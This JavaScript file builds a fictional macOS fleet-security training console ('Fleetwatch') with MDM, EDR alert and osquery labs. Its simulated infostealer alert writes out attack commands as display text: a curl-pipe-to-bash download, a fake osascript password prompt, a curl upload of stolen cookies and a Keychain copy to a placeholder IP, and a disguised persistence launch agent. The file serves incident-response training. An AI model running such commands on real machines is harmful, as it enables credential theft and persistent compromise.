/* =====================================================================
   lab-endpoint.js: Lab Portal console. "Fleetwatch", a fictional macOS
   fleet console combining device management (MDM profiles), EDR alerts
   and osquery-style live queries. Hosts, people and malware are made up.
   Not modelled on any specific product.
   ===================================================================== */
(function () {
  'use strict';
  const { esc, ic, head, guide, card, chip, sel, link, table, kv, toast } = LP;
  const S = LP.state('endpoint');
  const flag = k => LP.flag('endpoint', k);
  const BAD_AGENT = 'com.apple.updater';

  const h = (id, owner, model, os, fv, fw, edr, cb) => ({ id, owner, model, os, fv, fw, edr, cb, iso: false, last: id === 'MBA-SORTEGA' ? '2 hours ago' : 'Just now', agent: false });
  const DATA = {
    hosts: [
      h('MBP-JLEE', 'Jordan Lee', 'MacBook Pro 14" (M3)', '15.2', true, true, true, '5.4.0'),
      h('MBP-AKIM', 'Alex Kim', 'MacBook Pro 14" (M2)', '15.1', true, false, false, '5.2.1'),
      h('MBA-OBROWN', 'Olivia Brown', 'MacBook Air (M1)', '14.6', false, false, true, '5.1.0'),
      h('MBP-PRIYA', 'Priya Shah', 'MacBook Pro 16" (M3)', '15.2', true, true, true, '5.4.0'),
      h('MBA-SORTEGA', 'Sam Ortega', 'MacBook Air (M1)', '14.4', false, true, true, '5.2.1'),
      h('MBP-NROSSI', 'Nina Rossi', 'MacBook Pro 14" (M3)', '15.2', true, true, true, null),
      h('MBP-MPATEL', 'Maya Patel', 'MacBook Pro 14" (M3)', '15.1', true, false, true, '5.3.9'),
    ],
    profiles: [
      { id: 'filevault', name: 'FileVault disk encryption', desc: 'Turns on FileVault at next login and escrows the recovery key to the console.', on: false },
      { id: 'firewall', name: 'Application firewall + stealth mode', desc: 'Blocks unsolicited inbound connections.', on: false },
      { id: 'updates', name: 'Enforce macOS updates', desc: 'Installs the latest macOS within 7 days; deferral after that is not allowed.', on: false },
      { id: 'screenlock', name: 'Screen lock after 5 minutes', desc: 'Requires a password after sleep or screensaver.', on: true },
      { id: 'gatekeeper', name: 'Gatekeeper and XProtect', desc: 'Only notarised apps from identified developers can run.', on: true },
    ],
    alerts: [
      { id: 'E1', title: 'Infostealer behaviour: fake password prompt followed by data upload', host: 'MBP-JLEE', sev: 'High', time: 'Today, 10:02', status: 'New', tactic: 'Credential access → Exfiltration',
        killed: false, quarantined: false },
      { id: 'E2', title: 'Unsigned binary executed from Downloads', host: 'MBP-NROSSI', sev: 'Low', time: 'Yesterday, 16:20', status: 'New', tactic: 'Execution', note: 'invoice-tool: an internal finance script signed with the company certificate, which the sensor did not yet trust' },
    ],
    cbDeployed: false,
  };
  DATA.hosts.find(x => x.id === 'MBP-JLEE').agent = true;
  DATA.hosts.find(x => x.id === 'MBP-AKIM').agent = true;

  const NAV = [
    [null, [['overview', 'Overview', 'home']]],
    ['Devices', [['hosts', 'Hosts', 'laptop'], ['profiles', 'Configuration profiles', 'rules'], ['software', 'Software', 'pkg']]],
    ['Detect & respond', [['alerts', 'EDR alerts', 'bell'], ['osquery', 'Live query (osquery)', 'term']]],
  ];
  const H = id => S.hosts.find(x => x.id === id);
  const A = id => S.alerts.find(x => x.id === id);
  const ver = v => v.split('.').map(Number);
  const osOk = v => { const [a, b] = ver(v); return a > 15 || (a === 15 && b >= 1); };
  const issues = x => [!x.fv && 'FileVault off', !x.fw && 'Firewall off', !osOk(x.os) && 'macOS out of date', !x.edr && 'EDR sensor missing'].filter(Boolean);
  const yes = b => b ? chip('On', 'ok') : chip('Off', 'bad');

  /* osquery tables are built from the current fleet state. */
  function tables() {
    const hs = S.hosts, proc = [];
    hs.forEach(x => {
      proc.push({ hostname: x.id, pid: 1, name: 'launchd', path: '/sbin/launchd', cmdline: '/sbin/launchd', parent: 0 });
      proc.push({ hostname: x.id, pid: 412, name: 'Finder', path: '/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder', cmdline: 'Finder', parent: 1 });
      if (x.edr) proc.push({ hostname: x.id, pid: 300, name: 'edr-sensor', path: '/Library/Fleetwatch/edr-sensor', cmdline: 'edr-sensor --daemon', parent: 1 });
      if (x.agent) proc.push({ hostname: x.id, pid: 2290, name: 'updater', path: `/Users/${x.owner.split(' ')[0].toLowerCase()}/Library/Application Support/.updater/updater`, cmdline: 'updater --beacon 203.0.113.9', parent: 1 });
    });
    if (!A('E1').killed) proc.push({ hostname: 'MBP-JLEE', pid: 2207, name: 'osascript', path: '/usr/bin/osascript', cmdline: 'osascript -e display dialog "macOS needs your password…" with hidden answer', parent: 2201 },
      { hostname: 'MBP-JLEE', pid: 2201, name: 'bash', path: '/bin/bash', cmdline: 'bash (from: curl -s http://203.0.113.9/u.sh)', parent: 813 });
    return {
      processes: { cols: ['hostname', 'pid', 'name', 'path', 'cmdline', 'parent'], rows: proc },
      launchd: { cols: ['hostname', 'name', 'path', 'program', 'run_at_load'], rows: hs.flatMap(x => [
        { hostname: x.id, name: 'com.google.keystone.agent', path: '/Library/LaunchAgents/com.google.keystone.agent.plist', program: '/Library/Google/GoogleSoftwareUpdate/…/GoogleSoftwareUpdateAgent', run_at_load: 1 },
        ...(x.edr ? [{ hostname: x.id, name: 'io.fleetwatch.sensor', path: '/Library/LaunchDaemons/io.fleetwatch.sensor.plist', program: '/Library/Fleetwatch/edr-sensor', run_at_load: 1 }] : []),
        ...(x.agent ? [{ hostname: x.id, name: BAD_AGENT, path: `/Users/${x.owner.split(' ')[0].toLowerCase()}/Library/LaunchAgents/${BAD_AGENT}.plist`, program: '~/Library/Application Support/.updater/updater', run_at_load: 1 }] : [])]) },
      apps: { cols: ['hostname', 'name', 'bundle_version', 'path'], rows: hs.flatMap(x => [
        { hostname: x.id, name: 'Slack', bundle_version: '4.41.0', path: '/Applications/Slack.app' },
        { hostname: x.id, name: 'Google Chrome', bundle_version: '131.0', path: '/Applications/Google Chrome.app' },
        ...(x.cb ? [{ hostname: x.id, name: 'ChatterBox', bundle_version: x.cb, path: '/Applications/ChatterBox.app' }] : [])]) },
      disk_encryption: { cols: ['hostname', 'encrypted', 'type'], rows: hs.map(x => ({ hostname: x.id, encrypted: x.fv ? 1 : 0, type: x.fv ? 'APFS Encryption' : '' })) },
      os_version: { cols: ['hostname', 'name', 'version'], rows: hs.map(x => ({ hostname: x.id, name: 'macOS', version: x.os })) },
    };
  }
  const QEX = [
    ['Running processes', 'SELECT hostname, pid, name, cmdline\nFROM processes\nORDER BY hostname'],
    ['Disk encryption', 'SELECT hostname, encrypted\nFROM disk_encryption'],
    ['Startup items', 'SELECT hostname, name, path\nFROM launchd'],
    ['Installed apps', 'SELECT hostname, name, bundle_version\nFROM apps\nORDER BY name'],
  ];
  const PAGES = {};

  PAGES.overview = () => {
    const bad = S.hosts.filter(x => issues(x).length);
    return head('Fleet overview', `${S.hosts.length} Macs · Halcyon Labs (training simulator)`) +
      guide('the endpoint stack', 'Laptops are where phishing lands and where credentials live. Three tools work together: <b>MDM</b> enforces settings (encryption, firewall, updates) through configuration profiles; <b>EDR</b> watches process, file and network behaviour and lets you contain a host; <b>osquery</b> lets you ask the whole fleet a question in SQL, which is how you hunt for a second infected machine. Events stream to the ' + link('/siem/query', 'SIEM') + ' once its endpoint source is connected.') +
      `<div class="gw-grid3">
        ${card(`${ic('laptop')} Compliance`, `<b class="gw-big ${bad.length ? 't-bad' : 't-ok'}">${S.hosts.length - bad.length}/${S.hosts.length}</b><p>Macs meet the baseline</p>${link('hosts', 'View hosts')}`)}
        ${card(`${ic('bell')} EDR alerts`, `<b class="gw-big ${S.alerts.some(a => a.status !== 'Resolved') ? 't-bad' : 't-ok'}">${S.alerts.filter(a => a.status !== 'Resolved').length}</b><p>unresolved</p>${link('alerts', 'Open alerts')}`)}
        ${card(`${ic('term')} Live query`, `<p>Ask every Mac a question in SQL.</p>${link('osquery', 'Open osquery')}`)}
      </div>` +
      card('Baseline issues', table(['Host', 'Owner', 'Problems'], bad.map(x => `<tr class="click" data-go="hosts/${esc(x.id)}"><td><b>${esc(x.id)}</b></td><td>${esc(x.owner)}</td><td>${issues(x).map(i => chip(i, 'bad')).join(' ')}</td></tr>`).join(''), 'Every Mac meets the baseline.', 'flat'));
  };

  let hf = 'all';
  PAGES.hosts = arg => {
    const x = arg && H(arg);
    if (x) {
      flag('host_' + x.id);
      return `<div class="gw-crumb">${link('hosts', 'Hosts')} › ${esc(x.id)}</div>` + head(`${ic('laptop')} ${esc(x.id)}`, `${esc(x.owner)} · ${esc(x.model)} · macOS ${esc(x.os)}`, x.iso ? chip('Network isolated', 'bad') : chip('Online', 'ok')) +
        guide('containing a host', '<b>Network isolation</b> cuts the Mac off from everything except the EDR console, so malware can\'t reach its server or spread, while you can still investigate and fix it remotely. Release it only once it\'s clean, and remember the user\'s passwords and sessions may already be stolen.') +
        `<div class="gw-grid2">${card('Posture', kv([['FileVault', yes(x.fv)], ['Firewall', yes(x.fw)], ['macOS', osOk(x.os) ? chip(x.os, 'ok') : chip(x.os + ' (out of date)', 'bad')], ['EDR sensor', x.edr ? chip('Running', 'ok') : chip('Not installed', 'bad')], ['MDM', chip('Enrolled', 'ok')], ['Last seen', esc(x.last)]]))}
        ${card('Actions', `<div class="gw-actions">
          <button type="button" class="gw-btn ${x.iso ? '' : 'danger'}" data-host="iso:${esc(x.id)}">${x.iso ? 'Release from isolation' : 'Isolate from network'}</button>
          ${x.agent ? `<button type="button" class="gw-btn danger" data-host="agent:${esc(x.id)}">Remove launch agent ${BAD_AGENT}</button>` : ''}
          ${x.edr ? '' : `<button type="button" class="gw-btn primary" data-host="edr:${esc(x.id)}">Deploy EDR sensor</button>`}
          <button type="button" class="gw-btn" data-mock="Lock device">Lock</button><button type="button" class="gw-btn" data-mock="Erase device">Erase</button></div>`)}</div>`;
    }
    const F = { all: ['All', () => true], bad: ['Failing baseline', y => issues(y).length], iso: ['Isolated', y => y.iso] };
    return head('Hosts', `${S.hosts.length} Macs enrolled`) +
      guide('fleet posture', 'The baseline here is FileVault on, firewall on, macOS 15.1 or newer, and an EDR sensor running. A Mac with no EDR sensor is a blind spot: if it gets infected, nothing alerts.') +
      `<div class="gw-filters">${Object.entries(F).map(([k, [l]]) => `<button type="button" class="gw-fchip${hf === k ? ' on' : ''}" data-hf="${k}">${l}</button>`).join('')}</div>` +
      table(['Host', 'Owner', 'macOS', 'FileVault', 'Firewall', 'EDR', 'Status'], S.hosts.filter(F[hf][1]).map(y => `<tr class="click" data-go="hosts/${esc(y.id)}"><td><b>${esc(y.id)}</b><small class="t-mut">${esc(y.model)}</small></td><td>${esc(y.owner)}</td>
        <td>${osOk(y.os) ? esc(y.os) : `<b class="t-bad">${esc(y.os)}</b>`}</td><td>${yes(y.fv)}</td><td>${yes(y.fw)}</td><td>${y.edr ? chip('Running', 'ok') : chip('Missing', 'bad')}</td><td>${y.iso ? chip('Isolated', 'bad') : chip('Online', 'ok')}</td></tr>`).join(''));
  };

  PAGES.profiles = () => head('Configuration profiles', 'Settings pushed to every Mac by MDM') +
    guide('enforce, don\'t ask', 'A profile makes a setting mandatory and stops users turning it off. Scope new profiles to a pilot group first in real life; here, assigning to <b>All Macs</b> applies at next check-in.') +
    S.profiles.map(p => card('', `<div class="gw-polrow"><div><b>${esc(p.name)}</b><p class="t-mut">${esc(p.desc)}</p></div>${p.on ? `<span>${chip('Assigned: All Macs', 'ok')}</span>` : `<button type="button" class="gw-btn primary" data-prof="${esc(p.id)}">Assign to All Macs</button>`}</div>`)).join('');

  PAGES.software = () => {
    const cb = S.hosts.filter(x => x.cb);
    return head('Software', 'Managed app deployments') +
      guide('patching third-party apps', 'macOS updates don\'t patch third-party apps. When an advisory lands, use osquery to find which Macs have a vulnerable version, deploy the fixed one, then run the query again to <b>verify</b>: "we pushed it" and "it\'s installed everywhere" are different claims.') +
      card(`${ic('pkg')} ChatterBox`, `<div class="gw-alertbox">${ic('warn')}<div><b>Advisory HAL-2026-031 (fictional):</b> ChatterBox before 5.4.0 runs code from a crafted chat link. Fixed in 5.4.0.</div></div>
        ${kv([['Installed on', `${cb.length} Macs`], ['Versions', [...new Set(cb.map(x => x.cb))].sort().map(v => v < '5.4.0' ? chip(v, 'bad') : chip(v, 'ok')).join(' ')], ['Managed package', S.cbDeployed ? chip('5.4.0 deployed to All Macs', 'ok') : '5.4.0 available, not deployed']])}
        <div class="gw-actions">${S.cbDeployed ? '' : '<button type="button" class="gw-btn primary" data-cb="1">Deploy ChatterBox 5.4.0 to All Macs</button>'} ${link('osquery/apps', 'Check versions in osquery →')}</div>`);
  };

  /* -------------------------------------------------------------- alerts */
  PAGES.alerts = arg => {
    const a = arg && A(arg);
    if (a) {
      flag('alert_' + a.id);
      const x = H(a.host);
      const tree = a.id === 'E1' ? `<ul class="lp-tree"><li><code>launchd</code> <small>pid 1</small><ul><li><code>Terminal</code> <small>pid 812 · user jordan</small><ul><li><code>zsh</code> <small>pid 813</small><ul>
          <li class="${a.killed ? 'gone' : 'bad'}"><code>bash</code> <small>pid 2201</small> <span class="t-mut">from</span> <code>curl -s http://203.0.113.9/u.sh | bash</code>${a.killed ? ' ' + chip('Killed', 'grey') : ''}<ul>
            <li class="${a.killed ? 'gone' : 'bad'}"><code>osascript</code> <small>pid 2207</small> <code>display dialog "macOS needs your password to finish an update" with hidden answer</code></li>
            <li class="${a.killed ? 'gone' : 'bad'}"><code>curl</code> <small>pid 2215</small> <code>-F data=@/tmp/.k.zip https://203.0.113.9/up</code> <span class="t-bad">2.1 MB sent</span></li>
            <li class="${a.quarantined ? 'gone' : 'bad'}">${ic('log')} wrote <code>~/Library/LaunchAgents/${BAD_AGENT}.plist</code> (persistence)${a.quarantined ? ' ' + chip('Quarantined', 'grey') : ''}</li>
            <li class="${a.quarantined ? 'gone' : 'bad'}">${ic('log')} wrote <code>/tmp/.k.zip</code> (browser cookies, Keychain copy)${a.quarantined ? ' ' + chip('Quarantined', 'grey') : ''}</li></ul></li></ul></li></ul></li></ul></li></ul>`
        : `<p>${esc(a.note || '')}</p>`;
      return `<div class="gw-crumb">${link('alerts', 'EDR alerts')} › ${esc(a.id)}</div>` + head(esc(a.title), `${esc(a.host)} · ${esc(a.time)} · ${esc(a.tactic)}`, LP.sev(a.sev)) +
        guide('reading a process tree', 'The tree shows <b>what started what</b>. Here the user ran a command in Terminal (a "ClickFix" lure: a fake support page told them to paste it), which downloaded a script that faked a macOS password prompt, zipped browser cookies and the Keychain, uploaded them, and installed a <b>launch agent</b> to run again at every login. Contain first (isolate), then remove (kill, quarantine), then <b>hunt</b>: did anyone else run the same command?') +
        `<div class="gw-grid2">${card(`${ic('tree')} Process tree`, tree)}
        ${card('Respond', `${kv([['Host', link('hosts/' + a.host, esc(a.host)) + ' ' + (x.iso ? chip('Isolated', 'bad') : chip('Online', 'warn'))], ['Status', sel('alert.' + a.id, [['New', 'New'], ['In progress', 'In progress'], ['Resolved', 'Resolved'], ['False positive', 'False positive']], a.status)]])}
          <div class="gw-actions">${x.iso ? '' : `<button type="button" class="gw-btn danger" data-host="iso:${esc(x.id)}">Isolate host</button>`}
          ${a.id === 'E1' && !a.killed ? '<button type="button" class="gw-btn" data-al="kill:E1">Kill process tree</button>' : ''}
          ${a.id === 'E1' && !a.quarantined ? '<button type="button" class="gw-btn" data-al="quar:E1">Quarantine files</button>' : ''}
          ${a.id === 'E1' ? link('osquery/launchd', `<span class="gw-btn">${ic('term')} Hunt in osquery</span>`) : ''}</div>`)}</div>`;
    }
    return head('EDR alerts', 'Behavioural detections from the sensors') +
      guide('triage', 'High severity first. Not every alert is malware: an internal tool the sensor doesn\'t know yet is a <b>false positive</b>, and the right response is to close it and tune the rule (for example, trust your company\'s signing certificate).') +
      table(['Alert', 'Host', 'Severity', 'Status', 'Time'], S.alerts.map(a => `<tr class="click" data-go="alerts/${esc(a.id)}"><td><b>${esc(a.title)}</b><small class="t-mut">${esc(a.tactic)}</small></td><td>${esc(a.host)}</td><td>${LP.sev(a.sev)}</td><td>${chip(a.status, a.status === 'Resolved' || a.status === 'False positive' ? 'ok' : 'warn')}</td><td class="t-mut nowrap">${esc(a.time)}</td></tr>`).join(''));
  };

  /* -------------------------------------------------------------- osquery */
  let oq = QEX[0][1], ores = null, oerr = '', oApplied = '';
  const vulnHosts = () => S.hosts.filter(x => x.cb && x.cb < '5.4.0').map(x => x.id);
  function oexec() {
    oerr = ''; ores = null;
    try {
      ores = LP.sql(oq, tables());
      const hosts = new Set(ores.objs.map(o => o.hostname).filter(Boolean)), t = ores.table;
      if (t === 'launchd' && hosts.has('MBP-AKIM') && ores.objs.every(o => !o.name || o.name === BAD_AGENT) && ores.rows.length) flag('hunt_agent');
      if (t === 'disk_encryption' && ores.rows.length && ores.envs.every(e => e.encrypted === 0) && hosts.has('MBA-OBROWN')) flag('find_fv');
      if (t === 'apps' && /chatterbox/i.test(oq)) {
        const want = vulnHosts();
        if (want.length && want.every(v => hosts.has(v)) && [...hosts].every(v => want.includes(v))) flag('find_cb');
        if (S.cbDeployed && ores.rows.length === 0 && /bundle_version/i.test(oq)) flag('verify_cb');
      }
    } catch (e) { oerr = e.message; }
  }
  PAGES.osquery = arg => {
    if (arg && oApplied !== location.hash) { oApplied = location.hash; const ex = { launchd: QEX[2][1], apps: QEX[3][1], disk_encryption: QEX[1][1] }[arg]; if (ex) { oq = ex; oexec(); } }
    if (!ores && !oerr) oexec();
    const t = tables();
    return head('Live query', `osquery · runs on all ${S.hosts.length} Macs at once`) +
      guide('osquery', 'osquery exposes the operating system as SQL tables: processes, startup items, installed apps, disk encryption and hundreds more. One query fans out to every Mac and comes back in seconds, which makes it the fastest way to answer "where else is this?". Each row includes the <code>hostname</code> it came from.') +
      `<div class="lp-split"><aside class="gw-card lp-schema">${Object.entries(t).map(([n, v]) => `<h3>${ic('db')} ${n}</h3><p class="t-mut"><code>${v.cols.join('</code> <code>')}</code></p>`).join('')}
          <h3 style="margin-top:14px">Examples</h3>${QEX.map(([n], i) => `<button type="button" class="gw-btn sm lp-exbtn" data-oex="${i}">${esc(n)}</button>`).join('')}</aside>
        <div class="lp-editor"><div class="gw-card gw-query"><textarea class="lp-code" rows="6" spellcheck="false" data-in="oq" aria-label="osquery SQL">${esc(oq)}</textarea>
          <div class="gw-qrow" style="margin-top:10px"><button type="button" class="gw-btn primary" data-orun="1">${ic('play')} Run on all Macs</button><span class="t-mut">${ores ? `${ores.rows.length} row${ores.rows.length === 1 ? '' : 's'}` : ''}</span></div></div>
        ${oerr ? `<div class="gw-alertbox">${ic('warn')}<div><b>Query error:</b> ${esc(oerr)}</div></div>` : ''}
        ${ores ? LP.sqlTable(ores, o => o.name === BAD_AGENT || o.name === 'updater' || o.name === 'osascript') : ''}</div></div>`;
  };

  /* ================================================================ LABS */
  const LABS = [
    { id: 'stealer', name: 'Contain an infostealer', who: 'Jordan Lee · MBP-JLEE', steps: [
      { t: 'Open the infostealer alert and read the process tree', go: 'alerts/E1', ok: () => S.f.alert_E1 },
      { t: 'Isolate MBP-JLEE from the network', go: 'alerts/E1', ok: () => H('MBP-JLEE').iso },
      { t: 'Kill the process tree and quarantine the files', go: 'alerts/E1', ok: () => A('E1').killed && A('E1').quarantined },
      { t: 'Hunt the fleet in osquery: which other Mac has the same launch agent?', html: `Hunt the fleet in osquery: which other Mac has the <code>${BAD_AGENT}</code> launch agent? (return only that agent)`, go: 'osquery/launchd', ok: () => S.f.hunt_agent },
      { t: 'Isolate the second Mac and remove its launch agent', go: 'hosts/MBP-AKIM', ok: () => H('MBP-AKIM').iso && !H('MBP-AKIM').agent },
      { t: 'Resolve the alert', go: 'alerts/E1', ok: () => A('E1').status === 'Resolved' }],
      debrief: 'EDR caught Jordan\'s laptop, but Alex had run the same pasted command earlier and nothing fired, because his Mac had no EDR sensor. Only the osquery hunt found it. Next steps outside this console: reset both users\' passwords and sign them out everywhere, since their browser cookies were stolen.' },
    { id: 'baseline', name: 'Enforce the security baseline', who: 'All Macs', steps: [
      { t: 'Use osquery to list every Mac without disk encryption', go: 'osquery/disk_encryption', html: 'Use osquery to list every Mac without disk encryption (only the unencrypted ones). Hint: <code>WHERE encrypted = 0</code>', ok: () => S.f.find_fv },
      { t: 'Assign the FileVault profile to all Macs', go: 'profiles', ok: () => S.profiles.find(p => p.id === 'filevault').on },
      { t: 'Assign the firewall profile', go: 'profiles', ok: () => S.profiles.find(p => p.id === 'firewall').on },
      { t: 'Assign the macOS update profile', go: 'profiles', ok: () => S.profiles.find(p => p.id === 'updates').on },
      { t: 'Deploy the EDR sensor to every Mac that is missing it', go: 'hosts', ok: () => S.hosts.every(x => x.edr) }],
      debrief: 'Encryption protects a lost laptop, the firewall and updates shrink the attack surface, and the EDR sensor makes sure the next infection is noticed. Profiles enforce all of it, so it doesn\'t depend on people remembering.' },
    { id: 'vuln', name: 'Patch a vulnerable app across the fleet', who: 'ChatterBox < 5.4.0', steps: [
      { t: 'Query osquery for every Mac with ChatterBox older than 5.4.0 (and only those)', html: 'Query <code>apps</code> for every Mac with ChatterBox older than 5.4.0, and only those. Hint: <code>bundle_version &lt; \'5.4.0\'</code>', go: 'osquery/apps', ok: () => S.f.find_cb },
      { t: 'Deploy ChatterBox 5.4.0 to all Macs', go: 'software', ok: () => S.cbDeployed },
      { t: 'Run the same query again to verify nothing vulnerable is left', go: 'osquery', ok: () => S.f.verify_cb }],
      debrief: 'Find, fix, verify. Four Macs were exposed; two others were already current, and one never had the app. Re-running the query is the evidence you\'d attach to the ticket (or the compliance platform) to show the fix actually landed.' },
  ];

  /* -------------------------------------------------------------- actions */
  function set(key, v) {
    const [a, id] = key.split('.');
    if (a === 'alert') { const al = A(id); if (al) { al.status = v; if (v === 'Resolved' || v === 'False positive') toast(`Alert ${esc(id)} marked ${esc(v)}.`); } }
  }
  function click(t) {
    const hf2 = t.closest('[data-hf]'); if (hf2) { hf = hf2.dataset.hf; return true; }
    const hb = t.closest('[data-host]'); if (hb) { const [act, id] = hb.dataset.host.split(':'); const x = H(id); if (!x) return true;
      if (act === 'iso') { x.iso = !x.iso; toast(`${esc(id)} ${x.iso ? 'isolated: it can only talk to the EDR console now' : 'released from isolation'}.`); }
      if (act === 'agent') { x.agent = false; toast(`Launch agent removed from ${esc(id)} and the updater binary deleted.`); }
      if (act === 'edr') { x.edr = true; toast(`EDR sensor deployed to ${esc(id)}.`); }
      LP.changed(); if (ores) oexec(); return true; }
    const al = t.closest('[data-al]'); if (al) { const [act, id] = al.dataset.al.split(':'); const a = A(id); if (a) { if (act === 'kill') { a.killed = true; toast('Process tree killed (bash, osascript, curl).'); } else { a.quarantined = true; H(a.host).agent = false; toast('Launch agent and /tmp/.k.zip quarantined.'); } if (a.status === 'New') a.status = 'In progress'; LP.changed(); if (ores) oexec(); } return true; }
    const pr = t.closest('[data-prof]'); if (pr) { const p = S.profiles.find(x => x.id === pr.dataset.prof); if (p) { p.on = true;
      S.hosts.forEach(x => { if (p.id === 'filevault') x.fv = true; if (p.id === 'firewall') x.fw = true; if (p.id === 'updates') x.os = '15.2'; });
      LP.changed(); if (ores) oexec(); toast(`${esc(p.name)} assigned to all Macs.`); } return true; }
    if (t.closest('[data-cb]')) { S.cbDeployed = true; S.hosts.forEach(x => { if (x.cb) x.cb = '5.4.0'; }); LP.changed(); toast('ChatterBox 5.4.0 deployed. Now verify with osquery.'); return true; }
    if (t.closest('[data-orun]')) { const box = LP.root().querySelector('[data-in="oq"]'); if (box) oq = box.value; oexec(); return true; }
    const ex = t.closest('[data-oex]'); if (ex) { oq = QEX[+ex.dataset.oex][1]; oexec(); return true; }
    return false;
  }

  LP.register({
    id: 'endpoint', ver: 1, title: 'Fleetwatch (training)', home: 'overview', theme: 'th-ep', notice: 'fictional product',
    tile: { sec: 'detect', name: 'Endpoints (macOS)', sub: 'MDM, EDR & osquery', mark: 'EP', c: '#4f46e5', tags: 'mdm edr osquery macos laptop jamf kandji fleet crowdstrike sentinelone' },
    brand: { name: 'Fleetwatch', icon: 'laptop', search: 'Search hosts or pages' },
    data: () => DATA, nav: NAV, pages: PAGES, labs: LABS, set, click,
    badge: k => k === 'alerts' ? S.alerts.filter(a => a.status === 'New' || a.status === 'In progress').length : 0,
    search: q => S.hosts.filter(x => (x.id + x.owner).toLowerCase().includes(q)).map(x => ['hosts/' + x.id, x.id, x.owner]),
    input: t => { if (t.dataset.in === 'oq') oq = t.value; },
    keydown: e => { if (e.key === 'Enter' && (e.ctrlKey || e.metaKey) && e.target.dataset.in === 'oq') { e.preventDefault(); oq = e.target.value; oexec(); return true; } return false; },
    onReset: () => { oq = QEX[0][1]; ores = null; oerr = ''; oApplied = ''; hf = 'all'; },
    onSameRoute: () => { oApplied = ''; },
  });
})();
